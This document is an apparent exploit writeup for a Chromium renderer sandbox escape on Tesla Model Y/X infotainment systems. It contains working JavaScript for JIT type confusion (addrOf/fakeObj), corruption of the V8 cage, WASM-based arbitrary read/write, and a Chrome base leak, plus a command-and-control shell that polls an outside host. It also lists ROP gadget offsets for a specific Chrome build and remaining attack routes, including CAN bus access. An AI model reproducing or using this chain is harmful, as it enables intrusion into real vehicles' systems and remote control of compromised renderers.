# Tesla Chromium Renderer Sandbox Escape — Full Chain Writeup

**Target:** Tesla Model Y / Model X infotainment (all variants)
**Browser:** Chromium 136.0.7103.92 (Linux x86_64)
**Kernel:** Linux 5.4.294
**CPU:** AMD Ryzen Embedded
**RAM:** 8 GB
**Date:** 2026-03-29 (initial full chain), 2026-03-30 (dispatch swap confirmed)

---

## Overview

Full renderer sandbox escape achieved via a four-stage chain, resulting in an interactive JavaScript C2 shell inside the Tesla Chromium renderer process. The shell exposes arbitrary sandbox memory read/write, Chrome base address, and a fetch-based remote command interface.

```
Stage 1 : addrOf / fakeObj   (StoreStoreElimination JIT bug — CVE-2025-5419 pattern)
Stage 2 : sbxMemory DataView  (ArrayBuffer backing_store corruption → 34 GB cage view)
Stage 3 : arbRead / arbWrite  (V8 sandbox escape — issue 421403261, WASM GC sig confusion)
Stage 4 : ASLR bypass         (PartitionAlloc metadata → Chrome base leak)
Stage 5 : C2 Shell            (fetch polling, 2 s interval, read/write/scan/dump)
```

No Tesla-specific JS bindings exist (`window.tesla` / `cefQuery` — both absent). The attack surface is purely the V8/Blink renderer. MojoJS is disabled (`typeof Mojo === 'undefined'`), which is the renderer sandbox boundary.

---

## Stage 1: addrOf / fakeObj — JIT Type Confusion

### Vulnerability

`StoreStoreElimination` compiler pass in TurboFan incorrectly eliminates a store that is observable when a type guard fails mid-function. The result is a type-confused array slot: V8 reads a tagged pointer as a float (addrOf) or a float as a tagged pointer (fakeObj).

This is the same class of bug exploited by Petitoto/chromium-exploit-dev (CVE-2025-5419).

### Mechanism

```js
// addrOf: leak object pointer as float
function boom(i) {
    let arr = [1.1, 2.2, 3.3];      // HOLEY_DOUBLE_ELEMENTS
    arr[i];                           // type guard: i must be 0..2

    arr = [13.37, 13.37, 13.37];     // new allocation (same map)
    arr[0] = arr[i];                 // SSE eliminates store to arr[0]

    return arr[0];                   // reads raw tagged pointer as float
}
optimize(boom, 0);   // 150k iterations to trigger TurboFan
// fill heap with target object before calling boom(0)
```

TurboFan inlines `arr[0] = arr[i]` with a redundancy elimination that drops the assignment when `i === 0`. After optimization, calling `boom(0)` returns `arr[0]` **before** the store — i.e., whatever was at that heap position before allocation, which is the target object's tagged address.

### Constraints

- Each `addrOf`/`fakeObj` call burns one fresh TurboFan compilation slot.
- TurboFan allows approximately 4 fresh compilations before deoptimizing to Maglev or Ignition where the bug does not trigger.
- **All 4 slots are consumed by cage.js** (2 addrOf + 2 fakeObj). No further calls are possible after cage setup.

---

## Stage 2: sbxMemory — V8 Cage DataView (34 GB)

### Goal

Create a `DataView` whose `backing_store` points to sandbox base (offset 0), giving byte-granularity read/write over the entire V8 sandbox cage.

### V8 ArrayBuffer Memory Layout (Chrome 136, x86_64)

```
ArrayBuffer object (heap, tagged pointer):
  +0x14  byte_length       (uint32, Smi-encoded: real_len << 1)
  +0x1c  max_byte_length   (uint32, Smi-encoded)
  +0x24  backing_store_lo  (uint32) — sandbox-encoded: real_offset << 24
  +0x28  backing_store_hi  (uint32)
```

Writing `0n` (i.e., `0 << 24`) to the backing_store fields redirects the buffer to sandbox offset 0.

### Steps

1. `addrOf(sbx_buf)` — get compressed pointer of a 1-byte ArrayBuffer.
2. `addrOf(faker)` — get compressed pointer of a known float array (used as write gadget).
3. `fakeObj(faker_addr - 0x04)` → `fake_num` (Heap Number aliased to faker[1]).
4. `fakeObj(faker_addr - 0x10)` → `fake_obj` (float array aliased to faker[0]/[1]).
5. Scan kHeapNumberMap by incrementing until `typeof fake_num === 'number'`.
6. Use `fake_obj[0] = -Number.MAX_VALUE` pattern to write `0x7fffffff` to length fields.
7. Write `backing_store = 0` → `sbx_buf.byteLength` jumps to ~2 GB.

```js
let sbxMemory = new DataView(sbx_buf);
// Now sbxMemory covers entire V8 sandbox cage from offset 0
sbxMemory.getUint32(0x1000, true);  // reads sandbox offset 0x1000
```

---

## Stage 3: V8 Sandbox Escape — arbRead / arbWrite (Issue 421403261)

### Vulnerability

WASM GC allows runtime signature confusion between `(i64) -> i64` and `(i64) -> i32` function types by manipulating the `TypeInfo.supertypes` pointer directly through `sbxMemory`.

Issue 421403261: if `TypeInfo.supertypes[0]` of function `fn_l_l` is overwritten to point at `fn_i_l`'s map, the `call_indirect` type check treats them as compatible. V8 then runs `fn_l_l` (which returns i64) but interprets the return as i32 — the upper 32 bits become the array index.

### WASM Module Construction

```
Types:
  $u8arr      = array(i8, mutable)
  $sig_i_l    = (i64) -> i32         <- "expected" type
  $sig_l_l    = (i64) -> i64         <- fn_l_l: identity (local.get 0)

Functions:
  fn_i_l      (i64) -> i32   body: [i32.const 0]
  fn_l_l      (i64) -> i64   body: [local.get 0]    <- in table[0]
  alloc_u8arr (i32) -> ref   body: [array.new_default $u8arr]
  u8arr_get   (ref,i64)->i32 body: [call_indirect $sig_i_l]  <- OOB here
  u8arr_set   (ref,i64,i32)  body: [call_indirect $sig_i_l, array.set]
```

After `set_supertype(fn_l_l, fn_i_l)`:
- `u8arr_get(arr, LARGE_ADDR)` passes the type check.
- `fn_l_l(LARGE_ADDR)` runs, returns `LARGE_ADDR` as i64.
- V8 takes the low i32 as the array index.
- The array length was corrupted to `0xffffffff` → index is valid.
- Result: byte read at `u8arr_addr + LARGE_ADDR_low`.

By constructing `LARGE_ADDR = target - u8arr_addr - 0xb + i`, byte `i` of `target` is returned.

### arbRead / arbWrite Implementation

```js
function arbRead(addr) {
    let [u8arr_get, _, u8arr, u8arr_addr] = oob();
    let val = 0x0n;
    for (let i = 0n; i < 8n; i++) {
        let byte = u8arr_get(u8arr,
            addr - SANDBOX_BASE - BigInt(u8arr_addr) - 0xbn + i);
        val += BigInt(byte) << (i * 8n);
    }
    return val;   // little-endian 64-bit value
}
```

With `SANDBOX_BASE = 0n` (before metadata leak), this gives sandbox-relative R/W.
With `SANDBOX_BASE` set, it gives full 64-bit VAS read.

---

## Stage 4: ASLR Bypass — PartitionAlloc Metadata Leak

### Approach

PartitionAlloc stores a metadata page at `super_page_base + 0x1000` for each 2 MB super-page. This metadata contains absolute 64-bit pointers into Chrome's loaded binary (PartitionBucket objects, vtable pointers).

### Steps

1. Allocate a fresh `ArrayBuffer` — `victim = new ArrayBuffer(8192)`.
2. Read its `backing_store_lo/hi` from the sandbox via `sbxMemory`.
3. Decode: `bs_offset = backing_store >> 24` gives the super-page-relative offset.
4. `super_page_base = bs_offset & ~(0x200000 - 1)`.
5. `metadata_page = super_page_base + 0x1000`.
6. Redirect victim's backing_store to `metadata_page`.
7. Read `victimView.getBigUint64(0, true)` — this is a Chrome binary pointer.
8. `CHROME_BASE = ptr & ~0xFFFFFFn`.

```js
redirectTo(Number(metadata_offset));
var CHROME_BASE = victimView.getBigUint64(0, true) & ~0xFFFFFFn;
// metadata+0x20 contains a pointer into sandbox region
var _sbx_raw = victimView.getBigUint64(0x20, true);
var SANDBOX_BASE = ((_sbx_raw & ~0xFFFn) - 0x4000n) & ~0xFFFFFFFFn;
restoreBs();
```

**Verified addresses (2026-03-29):**
```
CHROME_BASE  = 0x55c7cc000000   (stable across sessions)
SANDBOX_BASE = varies per run   (0x2aec00000000, 0xfc00000000, etc.)
```

---

## Stage 5: C2 Shell

### Architecture

```
Tesla Renderer (Chromium renderer process, sandboxed)
        |  fetch() POST every 2 seconds
        v
fsd.haljeru.com:7177  (Cloudflare tunnel -> Express on localhost)
        |  /api/c2/command  ->  {"cmd": "read 1000 64"}
        |  /api/c2/result   <-  {"data": ["0x...", ...]}
        v
Operator (/c2 web terminal)
```

### Auto-Refresh Cancellation

**Critical detail:** The delivery page uses `setTimeout()` for auto-reload (not `<meta http-equiv="refresh">`). After the C2 shell establishes:

```js
clearTimeout(_refreshTimer);   // CORRECT — clears the JS timer
// DO NOT: window.stop()       // WRONG — kills renderer (Error 11 / SIGPIPE)
// DO NOT: meta.remove()       // WRONG — also crashes renderer on Tesla
```

### Command Handler

The C2 command dispatcher runs as an `async` switch statement. Indirect execution is used to avoid scope collisions:

```js
// CORRECT: indirect execution runs in global scope
let result = (0, Function)('return ' + code)();

// WRONG: direct eval runs in local scope, sees local 'hex', 'sbxMemory' etc.
// let result = eval(code);   <- causes collision with C2 handler vars
```

### Dispatch Handle Swap (Confirmed 2026-03-30)

Direct dispatch handle swap (JSFunction `+0x0c`) between two JIT-compiled functions successfully redirects execution:

```js
// fnA returns 0x1111, fnB returns 0x2222
let hA = sbxMemory.getUint32(untagPtr(addrOf(fnA)) + 0x0c, true);
let hB = sbxMemory.getUint32(untagPtr(addrOf(fnB)) + 0x0c, true);
sbxMemory.setUint32(untagPtr(addrOf(fnA)) + 0x0c, hB, true);
// fnA() now returns 0x2222
```

Handle diff between sequential JIT functions: **0x100** (256 bytes).
Cross-type swap (JS handle -> WASM handle): also works — fnA returns `0xDEAD1234`.

**Limitation:** swap goes to function entry point, not an arbitrary offset within the code object. Cannot jump into JIT constant pool (shellcode).

---

## Exploit Delivery Architecture

The HTML payload uses a single-scope concatenated module approach:

```js
let exploit = "";
let include = async (p) => { exploit += '\n' + await read(p); };
let run = async () => { await (0, Function)(exploit)(); exploit = ""; };
```

Module load order:
```
utils.js              — shared helpers (hex, assert, f2bi, bi2f, optimize)
wasm-module-builder.js — WASM bytecode construction (from V8 test suite)
stage1-memcor.js      — addrOf / fakeObj primitives
cage.js               — sbxMemory DataView construction
v8sbx-escape.js       — arbRead / arbWrite (issue 421403261)
trusted-rwx-tesla.js  — stage 2.5 marker, WASM fn + dispatch setup
stage5-native.js      — pre-compiled WASM fn, dispatch handle read
stage5-c2shell.js     — ASLR bypass + C2 shell poll loop
```

All modules share one JS scope. Checkpoint beacons (`POST /api/report/partial`) are injected as inline strings between modules for server-side timing and crash location.

---

## What Does NOT Work

### ExternalPointer Hijack (fn+0x20/+0x24)

Chrome 136 dispatches all JS/WASM calls through `JSDispatchTable` (indexed via `fn+0x0c` handle). The `ExternalPointer` field at `fn+0x20` is stale metadata:

- Overwriting with encoded `mprotect@plt` → zero effect.
- Both original and hijacked calls return same value.
- Previous "hijackOk" was a false positive: `fn_l_l(X)` returns `X` in both cases because `X` is passed in a callee-saved register that the function preserves regardless of what the EP field says.

### JSDispatchTable Probing from Sandbox

JSDT buffer is in process VAS, outside the sandbox. The `findr13` command can locate `IsolateData` in sandbox memory and read `jsdt_base_` at `r13+0x5950`, but the JSDT itself cannot be written through `sbxMemory` — it is not mapped inside the sandbox range.

---

## ROP Gadgets (Chrome 136.0.7103.92 Linux x86_64, verified)

```
pop rdi; ret           CHROME_BASE + 0x2f51885   bytes: 5f c3
pop rsi; ret           CHROME_BASE + 0x2d1f767   bytes: 5e c3
pop rdx; ret           CHROME_BASE + 0x2cea8c5   bytes: 5a c3
pop rax; ret           CHROME_BASE + 0x2cdf55c   bytes: 58 c3
pop rcx; ret           CHROME_BASE + 0x2cdf414   bytes: 59 c3
syscall; ret           CHROME_BASE + 0x42bd5d7   bytes: 0f 05 c3
mov [rdi], al; ret     CHROME_BASE + 0x512b895   bytes: 88 07 c3
mov [rdi], rsi; ret    CHROME_BASE + 0x7e1aafb   bytes: 48 89 37 c3
stosb; ret             CHROME_BASE + 0x2d9fc6c   bytes: aa c3
mprotect@plt           CHROME_BASE + 0xee28450
is_mojo_js_enabled_    CHROME_BASE + 0xfb74c3e   (RVA, page at 0xfb74000)
```

---

## Remaining Attack Surface

| Approach | Status | Blocker |
|----------|--------|---------|
| TPT BytecodeArray Hijack + ROP | Ready for car test | Need TPT base confirmed, BCA opcodes |
| CVE-2025-4609 (Mojo IPCZ escape) | Researching | Affects exact Chrome version |
| findr13 → JSDT entry overwrite | Partial | JSDT outside sandbox, need r13 |
| CAN bus (physical, X179 connector) | Ready | Physical access required |
